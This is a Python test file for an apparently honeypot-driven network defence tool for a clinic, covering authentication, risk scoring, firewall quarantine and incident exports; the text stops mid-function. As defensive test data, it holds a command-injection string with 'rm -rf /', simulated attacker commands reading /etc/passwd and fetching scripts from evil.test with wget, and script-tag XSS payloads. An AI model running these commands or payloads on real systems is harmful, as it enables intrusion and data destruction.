"""Tests for auth/RBAC, 3-tier risk policy, nftables sets, friendly names, and API."""

from __future__ import annotations

import asyncio
import subprocess
import sys
import time
from pathlib import Path
from typing import Any

import httpx
import pytest
from fastapi.testclient import TestClient
from starlette.websockets import WebSocketDisconnect

PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from backend import alerts
from backend.auth import DEFAULT_INGEST_KEY
from backend.containment import (
    get_active_rules,
    parse_nft_set_elements,
    quarantine_ip,
    release_ip,
    reset_dry_run_rules,
    validate_target_ip,
)
from backend.db import init_db, verify_audit_chain
from backend.devices import lookup_mac_address, resolve_friendly_name
from backend import engine as engine_module
from backend import main as main_module
from backend.main import app, reset_login_rate_limiter, reset_ws_tickets


INGEST_HEADERS = {"X-HMG-Ingest-Key": DEFAULT_INGEST_KEY}


def _login_headers(client: TestClient, **payload: str) -> dict[str, str]:
    resp = client.post("/api/auth/login", json=payload)
    assert resp.status_code == 200, resp.text
    token = resp.json()["access_token"]
    return {"Authorization": f"Bearer {token}"}


@pytest.fixture()
def api_client(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> TestClient:
    """Provide a FastAPI TestClient wired to an isolated DB and dry-run nftables."""
    db_file = tmp_path / "test_engine.db"
    monkeypatch.setenv("HMG_DB_PATH", str(db_file))
    monkeypatch.setenv("HMG_NFT_DRY_RUN", "1")
    monkeypatch.setenv("HMG_AUTH_DISABLED", "false")
    reset_dry_run_rules()
    reset_login_rate_limiter()
    reset_ws_tickets()
    engine_module.reset_ingest_rate_limiter()
    main_module.reset_health_audit_cache()
    init_db()
    with TestClient(app) as client:
        yield client
    reset_dry_run_rules()
    reset_login_rate_limiter()
    reset_ws_tickets()
    engine_module.reset_ingest_rate_limiter()
    main_module.reset_health_audit_cache()


def test_auth_and_rbac_enforcement(api_client: TestClient) -> None:
    # Health remains reachable
    health = api_client.get("/api/health")
    assert health.status_code == 200
    assert health.json()["status"] == "ok"

    # Unauthenticated requests rejected with 401
    assert api_client.get("/api/incidents").status_code == 401
    assert api_client.get("/api/devices").status_code == 401
    assert api_client.post("/api/quarantine/10.10.10.10").status_code == 401
    assert api_client.post("/api/settings/auto-block").status_code == 401
    assert api_client.get("/api/auth/me").status_code == 401

    # Event ingestion requires valid X-HMG-Ingest-Key
    sample_event = {
        "source_ip": "10.10.10.10",
        "target_ip": "10.10.10.1",
        "target_port": 8088,
        "honeypot_service": "http_decoy",
        "event_type": "http_probe",
        "details": {"path": "/"},
    }
    assert api_client.post("/api/events", json=sample_event).status_code == 401
    assert (
        api_client.post(
            "/api/events",
            json=sample_event,
            headers={"X-HMG-Ingest-Key": "wrong-key"},
        ).status_code
        == 401
    )

    # Wrong PIN / password rejected
    assert api_client.post("/api/auth/login", json={"pin": "0000"}).status_code == 401
    assert (
        api_client.post(
            "/api/auth/login",
            json={"username": "analyst", "password": "bad-password"},
        ).status_code
        == 401
    )

    # Owner login works and enforces RBAC (403 on analyst-only endpoints)
    owner_headers = _login_headers(api_client, pin="1234")
    me_owner = api_client.get("/api/auth/me", headers=owner_headers)
    assert me_owner.status_code == 200
    assert me_owner.json() == {"actor": "owner:clinic-staff", "role": "owner"}

    assert api_client.get("/api/incidents", headers=owner_headers).status_code == 200
    assert api_client.get("/api/devices", headers=owner_headers).status_code == 200
    assert api_client.get("/api/firewall/rules", headers=owner_headers).status_code == 403
    assert api_client.get("/api/audit", headers=owner_headers).status_code == 403
    assert api_client.get("/api/audit/verify", headers=owner_headers).status_code == 403
    assert api_client.get("/api/settings", headers=owner_headers).status_code == 403
    assert (
        api_client.post("/api/settings/auto-block", headers=owner_headers).status_code
        == 403
    )

    # Analyst login works and accesses everything
    analyst_headers = _login_headers(
        api_client, username="analyst", password="hmg-analyst-2026"
    )
    me_analyst = api_client.get("/api/auth/me", headers=analyst_headers)
    assert me_analyst.status_code == 200
    assert me_analyst.json() == {"actor": "analyst:analyst", "role": "analyst"}
    assert api_client.get("/api/firewall/rules", headers=analyst_headers).status_code == 200
    assert api_client.get("/api/audit", headers=analyst_headers).status_code == 200
    assert api_client.get("/api/audit/verify", headers=analyst_headers).status_code == 200
    assert api_client.get("/api/settings", headers=analyst_headers).status_code == 200


def test_containment_rejects_protected_and_out_of_subnet_ips(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setenv("HMG_NFT_DRY_RUN", "1")
    reset_dry_run_rules()

    for bad_ip in (
        "10.10.20.50",
        "10.10.10.1",
        "10.10.20.1",
        "8.8.8.8",
        "10.10.10.10; rm -rf /",
    ):
        with pytest.raises(ValueError):
            validate_target_ip(bad_ip)
        with pytest.raises(ValueError):
            quarantine_ip(bad_ip, reason="invalid test")

    assert validate_target_ip("10.10.10.10") == "10.10.10.10"
    first = quarantine_ip("10.10.10.10", reason="test", timeout_seconds=1800)
    second = quarantine_ip("10.10.10.10", reason="test", timeout_seconds=1800)
    assert first["action"] == "quarantined"
    assert first["timeout_seconds"] == 1800
    assert second["action"] == "already_quarantined"
    assert len(get_active_rules()) == 1


def test_nftables_set_commands_and_timeout_handling(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    calls: list[list[str]] = []

    def fake_run(cmd: list[str], **kwargs: Any) -> subprocess.CompletedProcess[str]:
        calls.append(cmd)
        if "add" in cmd and len(calls) == 2:
            return subprocess.CompletedProcess(
                cmd, 1, stdout="", stderr="Error: Could not process rule: File exists"
            )
        if "delete" in cmd and len(calls) == 4:
            return subprocess.CompletedProcess(
                cmd,
                1,
                stdout="",
                stderr="Error: Could not process rule: No such file or directory",
            )
        return subprocess.CompletedProcess(cmd, 0, stdout="", stderr="")

    monkeypatch.setattr(subprocess, "run", fake_run)

    res_add = quarantine_ip("10.10.10.10", timeout_seconds=900, dry_run=False)
    assert res_add["action"] == "quarantined"
    assert calls[0] == [
        "sudo",
        "-n",
        "nft",
        "add",
        "element",
        "inet",
        "hmg_guard",
        "quarantined_ips",
        "{",
        "10.10.10.10",
        "timeout",
        "900s",
        "}",
    ]

    res_dup = quarantine_ip("10.10.10.10", timeout_seconds=900, dry_run=False)
    assert res_dup["action"] == "already_quarantined"

    res_del = release_ip("10.10.10.10", dry_run=False)
    assert res_del["action"] == "released"
    assert res_del["removed"] is True
    assert calls[2] == [
        "sudo",
        "-n",
        "nft",
        "delete",
        "element",
        "inet",
        "hmg_guard",
        "quarantined_ips",
        "{",
        "10.10.10.10",
        "}",
    ]

    res_del_missing = release_ip("10.10.10.10", dry_run=False)
    assert res_del_missing["removed"] is False

    sample_table = (
        "table inet hmg_guard {\n"
        "\tset quarantined_ips {\n"
        "\t\ttype ipv4_addr\n"
        "\t\tflags timeout\n"
        "\t\ttimeout 1h\n"
        "\t\telements = { 10.10.10.10 timeout 15m expires 14m52s }\n"
        "\t}\n"
        "\tchain forward {\n"
        "\t\ttype filter hook forward priority filter; policy accept;\n"
        "\t\tip saddr @quarantined_ips ip daddr 10.10.20.50 drop\n"
        "\t}\n"
        "}"
    )
    parsed = parse_nft_set_elements(sample_table)
    assert len(parsed) == 1
    assert parsed[0]["ip"] == "10.10.10.10"
    assert parsed[0]["timeout"] == "15m"
    assert parsed[0]["expires"] == "14m52s"

    # Also verify space-indented nft output parses cleanly
    space_indented_table = sample_table.replace("\t", "    ")
    parsed_spaces = parse_nft_set_elements(space_indented_table)
    assert len(parsed_spaces) == 1
    assert parsed_spaces[0]["ip"] == "10.10.10.10"
    assert parsed_spaces[0]["timeout"] == "15m"
    assert parsed_spaces[0]["expires"] == "14m52s"


def test_three_tier_risk_policy_and_multi_protocol_bonus(
    api_client: TestClient,
) -> None:
    owner_headers = _login_headers(api_client, pin="1234")
    analyst_headers = _login_headers(
        api_client, username="analyst", password="hmg-analyst-2026"
    )

    # 1. Single SMB probe (+30) -> noise tier (logged in DB, hidden from ?view=owner)
    smb_resp = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 44100,
            "target_ip": "10.10.10.1",
            "target_port": 4450,
            "honeypot_service": "smb_decoy",
            "event_type": "smb_probe",
            "details": {"shares": ["Billing", "IPC$"]},
            "timestamp": "2026-12-18T11:30:00Z",
        },
    )
    assert smb_resp.status_code == 201
    assert smb_resp.json()["risk_score"] == 30
    assert smb_resp.json()["risk_tier"] == "noise"
    assert smb_resp.json()["incident"]["risk_tier"] == "noise"

    assert api_client.get("/api/incidents?view=owner", headers=owner_headers).json() == []
    detective_list = api_client.get("/api/incidents", headers=analyst_headers).json()
    assert len(detective_list) == 1
    assert detective_list[0]["risk_tier"] == "noise"

    # 2. 3 HTTP probes including /admin on another device (+25 + 20 = 45) -> medium tier
    for idx, path in enumerate(("/admin", "/login", "/.env")):
        r = api_client.post(
            "/api/events",
            headers=INGEST_HEADERS,
            json={
                "source_ip": "10.10.10.20",
                "source_port": 45000 + idx,
                "target_ip": "10.10.10.1",
                "target_port": 8088,
                "honeypot_service": "http_decoy",
                "event_type": "http_sensitive_probe",
                "details": {"method": "GET", "path": path, "user_agent": "curl/8.5.0"},
                "timestamp": f"2026-12-18T11:31:0{idx}Z",
            },
        )
        assert r.status_code == 201

    medium_incidents = api_client.get(
        "/api/incidents?view=owner", headers=owner_headers
    ).json()
    assert len(medium_incidents) == 1
    med = medium_incidents[0]
    for stripped in (
        "risk_breakdown",
        "risk_score",
        "risk_tier",
        "severity",
        "mitre_tags",
        "iocs",
        "replay_steps",
    ):
        assert stripped not in med
    assert med["status"] == "pending_approval"
    assert med["friendly_name"] == "Front Desk PC"
    assert med["device_name"] == "Front Desk PC"
    assert "Front Desk PC" in med["owner_summary"]
    assert "Block or Dismiss" in med["owner_summary"]

    analyst_med = [
        inc
        for inc in api_client.get("/api/incidents", headers=analyst_headers).json()
        if inc["source_ip"] == "10.10.10.20"
    ][0]
    assert analyst_med["risk_score"] == 45
    assert analyst_med["risk_tier"] == "medium"
    assert get_active_rules() == []

    # 3. HTTP probe on 10.10.10.10 (already has SMB) triggers multi-protocol bonus:
    # SMB (+30) + HTTP sensitive (+25) + multi-protocol (+20) = 75 -> high, auto_quarantined
    http_lateral = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 44101,
            "target_ip": "10.10.10.1",
            "target_port": 8088,
            "honeypot_service": "http_decoy",
            "event_type": "http_sensitive_probe",
            "details": {"method": "GET", "path": "/admin", "user_agent": "curl/8.5.0"},
            "timestamp": "2026-12-18T11:31:30Z",
        },
    )
    assert http_lateral.status_code == 201
    lat = http_lateral.json()
    assert lat["risk_score"] == 75
    assert lat["risk_tier"] == "high"
    assert lat["incident"]["status"] == "auto_quarantined"
    assert any(
        r["rule_id"] == "multi_protocol_lateral_movement" and r["points"] == 20
        for r in lat["risk_breakdown"]
    )
    assert "Unknown Device (10.10.10.10)" in lat["incident"]["owner_summary"]
    assert "Clinic Billing Server" in lat["incident"]["owner_summary"]
    assert "Undo" in lat["incident"]["owner_summary"]
    assert all(
        "defense evasion" not in (r.get("mitre_tactic", "").lower())
        and "ta0005" not in (r.get("mitre_id", "").lower())
        for r in lat["risk_breakdown"]
    )


def test_high_risk_ssh_mitre_v20_firewall_table_and_audit_actors(
    api_client: TestClient,
) -> None:
    owner_headers = _login_headers(api_client, pin="1234")
    analyst_headers = _login_headers(
        api_client, username="analyst", password="hmg-analyst-2026"
    )

    api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 51001,
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_login_attempt",
            "details": {"username": "root", "password": "synthetic-password", "session_id": "sess-1"},
            "timestamp": "2026-12-18T11:32:00Z",
        },
    )
    cmd_resp = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 51001,
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_command",
            "details": {
                "username": "root",
                "command": "cat /etc/passwd",
                "session_id": "sess-1",
            },
            "timestamp": "2026-12-18T11:32:20Z",
        },
    )
    body = cmd_resp.json()
    assert body["risk_score"] == 80
    assert body["risk_tier"] == "high"
    assert body["incident"]["status"] == "auto_quarantined"

    incident_id = body["incident"]["id"]
    owner_detail = api_client.get(
        f"/api/incidents/{incident_id}", headers=owner_headers
    ).json()
    assert "mitre_tags" not in owner_detail
    detail = api_client.get(
        f"/api/incidents/{incident_id}", headers=analyst_headers
    ).json()
    mitre_ids = {tag["id"] for tag in detail["mitre_tags"]}
    assert "T1110" in mitre_ids
    assert "T1087" in mitre_ids
    assert all(tag.get("tactic") != "Defense Evasion" for tag in detail["mitre_tags"])

    # Firewall rules endpoint returns live table output & set elements
    fw = api_client.get("/api/firewall/rules", headers=analyst_headers).json()
    assert fw["table"] == "inet hmg_guard"
    assert fw["set"] == "quarantined_ips"
    assert "set quarantined_ips" in fw["raw"]
    assert fw["count"] == 1
    assert fw["elements"][0]["ip"] == "10.10.10.10"

    # Owner releases IP; analyst toggles auto-block -> actors logged in audit chain
    rel_resp = api_client.post("/api/release/10.10.10.10", headers=owner_headers)
    assert rel_resp.status_code == 200
    assert rel_resp.json()["incidents"][0]["status"] == "released"

    toggle_resp = api_client.post(
        "/api/settings/auto-block", headers=analyst_headers
    )
    assert toggle_resp.status_code == 200
    assert toggle_resp.json()["auto_block_enabled"] is False

    audit_entries = api_client.get("/api/audit", headers=analyst_headers).json()
    actors = {entry["actor"] for entry in audit_entries}
    assert "system:auto-block" in actors
    assert "owner:clinic-staff" in actors
    assert "analyst:analyst" in actors

    verify_res = verify_audit_chain()
    assert verify_res["valid"] is True
    assert verify_res["broken_at_id"] is None


def test_friendly_device_names_and_mac_lookup_fallback(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    assert resolve_friendly_name("10.10.10.20") == "Front Desk PC"
    assert resolve_friendly_name("10.10.20.50") == "Clinic Billing Server"
    assert resolve_friendly_name("10.10.10.10") == "Unknown Device (10.10.10.10)"

    def fake_fail(*args: Any, **kwargs: Any) -> Any:
        raise FileNotFoundError("ip binary unavailable")

    monkeypatch.setattr(subprocess, "run", fake_fail)
    assert lookup_mac_address("10.10.10.20") is None

    def fake_neigh(*args: Any, **kwargs: Any) -> subprocess.CompletedProcess[str]:
        return subprocess.CompletedProcess(
            args[0],
            0,
            stdout="10.10.10.20 dev br-lan lladdr AA:BB:CC:DD:EE:FF REACHABLE\n",
            stderr="",
        )

    monkeypatch.setattr(subprocess, "run", fake_neigh)
    assert lookup_mac_address("10.10.10.20") == "aa:bb:cc:dd:ee:ff"


def test_settings_disable_auto_block_keeps_high_risk_pending_and_ws(
    api_client: TestClient,
) -> None:
    owner_headers = _login_headers(api_client, pin="1234")
    analyst_headers = _login_headers(
        api_client, username="analyst", password="hmg-analyst-2026"
    )

    api_client.post(
        "/api/settings/auto-block",
        headers=analyst_headers,
        json={"auto_block_enabled": False},
    )

    # Missing ticket, legacy ?token= JWT, and invalid tickets are rejected with 1008
    raw_jwt = analyst_headers["Authorization"].split(" ", 1)[1]
    with pytest.raises(WebSocketDisconnect) as exc_missing:
        with api_client.websocket_connect("/ws"):
            pass
    assert exc_missing.value.code == 1008

    with pytest.raises(WebSocketDisconnect) as exc_legacy_token:
        with api_client.websocket_connect(f"/ws?token={raw_jwt}"):
            pass
    assert exc_legacy_token.value.code == 1008

    with pytest.raises(WebSocketDisconnect) as exc_invalid:
        with api_client.websocket_connect("/ws?ticket=invalid-ticket"):
            pass
    assert exc_invalid.value.code == 1008

    # Unauthenticated ws-ticket request is rejected
    assert api_client.post("/api/ws-ticket").status_code == 401

    # Expired ticket is rejected with 1008
    expired_resp = api_client.post("/api/ws-ticket", headers=analyst_headers)
    assert expired_resp.status_code == 200
    expired_ticket = expired_resp.json()["ticket"]
    main_module._WS_TICKETS[expired_ticket] = (
        "analyst:analyst",
        "analyst",
        time.monotonic() - 1.0,
    )
    with pytest.raises(WebSocketDisconnect) as exc_expired:
        with api_client.websocket_connect(f"/ws?ticket={expired_ticket}"):
            pass
    assert exc_expired.value.code == 1008

    # Valid single-use ticket connects cleanly and receives broadcasts
    ticket_resp = api_client.post("/api/ws-ticket", headers=analyst_headers)
    assert ticket_resp.status_code == 200
    ws_ticket = ticket_resp.json()["ticket"]
    with api_client.websocket_connect(f"/ws?ticket={ws_ticket}") as ws:
        api_client.post(
            "/api/events",
            headers=INGEST_HEADERS,
            json={
                "source_ip": "10.10.10.20",
                "target_ip": "10.10.10.1",
                "target_port": 2222,
                "honeypot_service": "ssh_decoy",
                "event_type": "ssh_login_attempt",
                "details": {"username": "nurse", "session_id": "s-20"},
                "timestamp": "2026-12-18T11:36:00Z",
            },
        )
        ws_msg = ws.receive_json()
        assert ws_msg["type"] == "event_received"
        assert ws_msg["data"]["friendly_name"] == "Front Desk PC"

        resp = api_client.post(
            "/api/events",
            headers=INGEST_HEADERS,
            json={
                "source_ip": "10.10.10.20",
                "target_ip": "10.10.10.1",
                "target_port": 2222,
                "honeypot_service": "ssh_decoy",
                "event_type": "ssh_command",
                "details": {
                    "username": "nurse",
                    "command": "wget http://evil.test/a.sh",
                    "session_id": "s-20",
                },
                "timestamp": "2026-12-18T11:36:10Z",
            },
        )
        assert resp.json()["risk_score"] == 80
        assert resp.json()["risk_tier"] == "high"
        assert resp.json()["incident"]["status"] == "pending_approval"
        assert any(tag["id"] == "T1105" for tag in resp.json()["mitre_tags"])
        assert get_active_rules() == []

    # Reusing the consumed ticket MUST be rejected with 1008
    with pytest.raises(WebSocketDisconnect) as exc_reused:
        with api_client.websocket_connect(f"/ws?ticket={ws_ticket}"):
            pass
    assert exc_reused.value.code == 1008

    # Manual quarantine by owner, protected IP still blocked with 400
    q_resp = api_client.post("/api/quarantine/10.10.10.20", headers=owner_headers)
    assert q_resp.status_code == 200
    assert q_resp.json()["incident"]["status"] == "quarantined"
    assert (
        api_client.post("/api/quarantine/10.10.20.50", headers=owner_headers).status_code
        == 400
    )

    inc_id = q_resp.json()["incident"]["id"]
    # Release active kernel block first (dismissing an enforced host returns 409)
    assert api_client.post("/api/release/10.10.10.20", headers=owner_headers).status_code == 200
    dismiss_resp = api_client.post(
        f"/api/incidents/{inc_id}/dismiss", headers=owner_headers
    )
    assert dismiss_resp.status_code == 200
    assert dismiss_resp.json()["status"] == "dismissed"

    devices = api_client.get("/api/devices", headers=owner_headers).json()
    assert devices[0]["ip_address"] == "10.10.10.20"
    assert devices[0]["friendly_name"] == "Front Desk PC"
    assert devices[0]["event_count"] == 2
    assert api_client.get("/api/audit/verify", headers=analyst_headers).json()["valid"] is True


def test_redis_probe_scoring_and_multi_protocol_correlation(
    api_client: TestClient,
) -> None:
    # Single Redis INFO probe (+25, T1046) -> noise tier
    info_resp = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 49001,
            "target_ip": "10.10.10.1",
            "target_port": 6379,
            "honeypot_service": "redis_decoy",
            "event_type": "redis_probe",
            "details": {"command": "INFO"},
            "timestamp": "2026-12-19T10:40:00Z",
        },
    )
    assert info_resp.status_code == 201
    assert info_resp.json()["risk_score"] == 25
    assert info_resp.json()["risk_tier"] == "noise"
    assert any(t["id"] == "T1046" for t in info_resp.json()["mitre_tags"])

    # Redis AUTH (+30, T1110) + HTTP sensitive (/admin, +25, T1190) +
    # multi-protocol bonus (+20, T1021) = 75 -> high, auto_quarantined
    auth_resp = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 49001,
            "target_ip": "10.10.10.1",
            "target_port": 6379,
            "honeypot_service": "redis_decoy",
            "event_type": "redis_probe",
            "details": {
                "command": "AUTH",
                "password_redacted": True,
                "password_length": 16,
            },
            "timestamp": "2026-12-19T10:40:10Z",
        },
    )
    assert auth_resp.status_code == 201
    assert auth_resp.json()["risk_score"] == 30
    assert any(t["id"] == "T1110" for t in auth_resp.json()["mitre_tags"])

    http_resp = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 49002,
            "target_ip": "10.10.10.1",
            "target_port": 8088,
            "honeypot_service": "http_decoy",
            "event_type": "http_sensitive_probe",
            "details": {"method": "GET", "path": "/admin"},
            "timestamp": "2026-12-19T10:40:20Z",
        },
    )
    assert http_resp.status_code == 201
    body = http_resp.json()
    assert body["risk_score"] == 75
    assert body["risk_tier"] == "high"
    assert body["incident"]["status"] == "auto_quarantined"
    assert any(
        r["rule_id"] == "multi_protocol_lateral_movement" and "REDIS" in r["reason"]
        for r in body["risk_breakdown"]
    )
    assert "internal cache service" in body["incident"]["owner_summary"]


def test_exports_stix_blocklist_brief_xss_and_rbac(
    api_client: TestClient,
) -> None:
    owner_headers = _login_headers(api_client, pin="1234")
    analyst_headers = _login_headers(
        api_client, username="analyst", password="hmg-analyst-2026"
    )

    # Create a high-risk incident containing untrusted <script> and external URL IOCs
    api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 52001,
            "target_ip": "10.10.10.1",
            "target_port": 8088,
            "honeypot_service": "http_decoy",
            "event_type": "http_sensitive_probe",
            "details": {
                "method": "GET",
                "path": "/admin?<script>alert(1)</script>",
                "user_agent": "curl/8.5.0",
            },
            "timestamp": "2026-12-20T11:00:00Z",
        },
    )
    api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 52002,
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_login_attempt",
            "details": {"username": "root", "session_id": "s-exp"},
            "timestamp": "2026-12-20T11:00:10Z",
        },
    )
    last_resp = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 52002,
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_command",
            "details": {
                "username": "root",
                "command": "wget http://evil.test/p.sh #<script>alert(2)</script>",
                "session_id": "s-exp",
            },
            "timestamp": "2026-12-20T11:00:20Z",
        },
    )
    inc_id = last_resp.json()["incident"]["id"]

    # Error handling: bad format (400) and missing incident (404)
    assert (
        api_client.get(
            f"/api/incidents/{inc_id}/export?format=xml", headers=analyst_headers
        ).status_code
        == 400
    )
    assert (
        api_client.get(
            "/api/incidents/9999/export?format=stix", headers=analyst_headers
        ).status_code
        == 404
    )

    # RBAC: owner blocked from stix/blocklist (403), allowed on brief (200)
    assert (
        api_client.get(
            f"/api/incidents/{inc_id}/export?format=stix", headers=owner_headers
        ).status_code
        == 403
    )
    assert (
        api_client.get(
            f"/api/incidents/{inc_id}/export?format=blocklist", headers=owner_headers
        ).status_code
        == 403
    )
    brief_resp = api_client.get(
        f"/api/incidents/{inc_id}/export?format=brief", headers=owner_headers
    )
    assert brief_resp.status_code == 200
    assert "text/html" in brief_resp.headers["content-type"]
    assert f'filename="hmg-incident-{inc_id}.html"' in brief_resp.headers[
        "content-disposition"
    ]
    assert "<script>" not in brief_resp.text
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in brief_resp.text
    assert "&lt;script&gt;alert(2)&lt;/script&gt;" in brief_resp.text

    # STIX 2.1 bundle validation
    stix_resp = api_client.get(
        f"/api/incidents/{inc_id}/export?format=stix", headers=analyst_headers
    )
    assert stix_resp.status_code == 200
    assert "application/stix+json" in stix_resp.headers["content-type"]
    assert f'filename="hmg-incident-{inc_id}.stix.json"' in stix_resp.headers[
        "content-disposition"
    ]
    bundle = stix_resp.json()
    assert bundle["type"] == "bundle"
    assert bundle["spec_version"] == "2.1"
    assert bundle["id"].startswith("bundle--")

    objs = bundle["objects"]
    types = {o["type"] for o in objs}
    assert {"identity", "indicator", "attack-pattern", "note"}.issubset(types)
    indicators = [o for o in objs if o["type"] == "indicator"]
    assert any(
        o["pattern"] == "[ipv4-addr:value = '10.10.10.10']" for o in indicators
    )
    assert any(
        o["pattern"] == "[url:value = 'http://evil.test/p.sh']" for o in indicators
    )
    patterns = [o for o in objs if o["type"] == "attack-pattern"]
    assert any(
        ref["source_name"] == "mitre-attack" and ref["external_id"] == "T1110"
        for ap in patterns
        for ref in ap["external_references"]
    )
    assert any(
        ref["source_name"] == "mitre-attack" and ref["external_id"] == "T1105"
        for ap in patterns
        for ref in ap["external_references"]
    )

    # Blocklist validation: excludes protected/gateway IPs
    bl_resp = api_client.get(
        f"/api/incidents/{inc_id}/export?format=blocklist", headers=analyst_headers
    )
    assert bl_resp.status_code == 200
    assert "text/plain" in bl_resp.headers["content-type"]
    assert f'filename="hmg-incident-{inc_id}.txt"' in bl_resp.headers[
        "content-disposition"
    ]
    data_lines = [
        line.strip()
        for line in bl_resp.text.splitlines()
        if line.strip() and not line.strip().startswith("#")
    ]
    assert "10.10.10.10" in data_lines
    assert "http://evil.test/p.sh" in data_lines
    assert "10.10.10.1" not in data_lines
    assert "10.10.20.1" not in data_lines
    assert "10.10.20.50" not in data_lines

    # Audit log captures exports with actors and stays valid
    audit_rows = api_client.get("/api/audit", headers=analyst_headers).json()
    export_rows = [r for r in audit_rows if r["action"] == "incident_exported"]
    assert len(export_rows) == 3
    assert {r["actor"] for r in export_rows} == {"owner:clinic-staff", "analyst:analyst"}
    assert api_client.get("/api/audit/verify", headers=analyst_headers).json()["valid"] is True


def test_alerts_skip_noise_fire_on_medium_high_and_handle_errors(
    api_client: TestClient,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    analyst_headers = _login_headers(
        api_client, username="analyst", password="hmg-analyst-2026"
    )

    # Initially unconfigured -> booleans False
    s_off = api_client.get("/api/settings", headers=analyst_headers).json()
    assert s_off["alerts_configured"] == {"webhook": False, "telegram": False}

    secret_webhook = "https://hooks.example.test/super-secret-path"
    secret_tg_token = "123456:TOP_SECRET_TG_TOKEN"
    secret_chat_id = "-100999999"
    monkeypatch.setenv("HMG_WEBHOOK_URL", secret_webhook)
    monkeypatch.setenv("HMG_TELEGRAM_BOT_TOKEN", secret_tg_token)
    monkeypatch.setenv("HMG_TELEGRAM_CHAT_ID", secret_chat_id)

    # Settings expose booleans ONLY, never leaking secrets/URLs
    s_on = api_client.get("/api/settings", headers=analyst_headers)
    assert s_on.status_code == 200
    assert s_on.json()["alerts_configured"] == {"webhook": True, "telegram": True}
    assert secret_webhook not in s_on.text
    assert secret_tg_token not in s_on.text
    assert secret_chat_id not in s_on.text

    sent_posts: list[tuple[str, dict[str, Any]]] = []

    class MockClient:
        def __init__(self, *args: Any, **kwargs: Any) -> None:
            pass

        async def __aenter__(self) -> MockClient:
            return self

        async def __aexit__(self, *args: Any) -> None:
            return None

        async def post(self, url: str, json: dict[str, Any], **kwargs: Any) -> httpx.Response:
            sent_posts.append((url, json))
            return httpx.Response(status_code=200, json={"ok": True})

    monkeypatch.setattr(alerts.httpx, "AsyncClient", MockClient)

    noise_inc = {
        "id": 1,
        "source_ip": "10.10.10.10",
        "risk_score": 25,
        "risk_tier": "noise",
        "status": "pending_approval",
        "owner_summary": "Low risk",
    }
    med_inc = {
        "id": 2,
        "source_ip": "10.10.10.10",
        "risk_score": 45,
        "risk_tier": "medium",
        "status": "pending_approval",
        "owner_summary": "Medium risk",
    }
    high_inc = {
        "id": 3,
        "source_ip": "10.10.10.10",
        "risk_score": 80,
        "risk_tier": "high",
        "status": "auto_quarantined",
        "owner_summary": "High risk",
    }

    assert asyncio.run(alerts.send_incident_alert(noise_inc)) == {
        "webhook": False,
        "telegram": False,
    }
    assert sent_posts == []

    assert asyncio.run(alerts.send_incident_alert(med_inc)) == {
        "webhook": True,
        "telegram": True,
    }
    assert asyncio.run(alerts.send_incident_alert(high_inc)) == {
        "webhook": True,
        "telegram": True,
    }
    assert len(sent_posts) == 4
    assert sent_posts[0][0] == secret_webhook
    assert f"bot{secret_tg_token}/sendMessage" in sent_posts[1][0]

    # Timeout/network failure must never raise
    class FailingClient:
        def __init__(self, *args: Any, **kwargs: Any) -> None:
            pass

        async def __aenter__(self) -> FailingClient:
            return self

        async def __aexit__(self, *args: Any) -> None:
            return None

        async def post(self, url: str, json: dict[str, Any], **kwargs: Any) -> Any:
            raise httpx.ReadTimeout("timed out")

    monkeypatch.setattr(alerts.httpx, "AsyncClient", FailingClient)
    res_fail = asyncio.run(alerts.send_incident_alert(high_inc))
    assert res_fail == {"webhook": False, "telegram": False}


def test_security_headers_and_login_rate_limit(api_client: TestClient) -> None:
    health = api_client.get("/api/health")
    assert health.status_code == 200
    assert health.headers["x-content-type-options"] == "nosniff"
    assert health.headers["x-frame-options"] == "DENY"
    assert health.headers["referrer-policy"] == "no-referrer"
    assert (
        health.headers["permissions-policy"]
        == "camera=(), microphone=(), geolocation=()"
    )

    # Successful logins must NOT count toward the failure limit
    for _ in range(3):
        ok_resp = api_client.post("/api/auth/login", json={"pin": "1234"})
        assert ok_resp.status_code == 200

    # First 5 failed logins return 401
    for _ in range(5):
        fail_resp = api_client.post("/api/auth/login", json={"pin": "9999"})
        assert fail_resp.status_code == 401
        assert fail_resp.headers["x-content-type-options"] == "nosniff"
        assert fail_resp.headers["x-frame-options"] == "DENY"

    # 6th attempt within 60s returns 429
    blocked = api_client.post("/api/auth/login", json={"pin": "1234"})
    assert blocked.status_code == 429
    assert (
        blocked.json()["detail"]
        == "Too many failed login attempts. Try again in 60 seconds."
    )


def test_protection_audit_actors_for_owner_and_analyst(
    api_client: TestClient,
) -> None:
    owner_headers = _login_headers(api_client, pin="1234")
    analyst_headers = _login_headers(
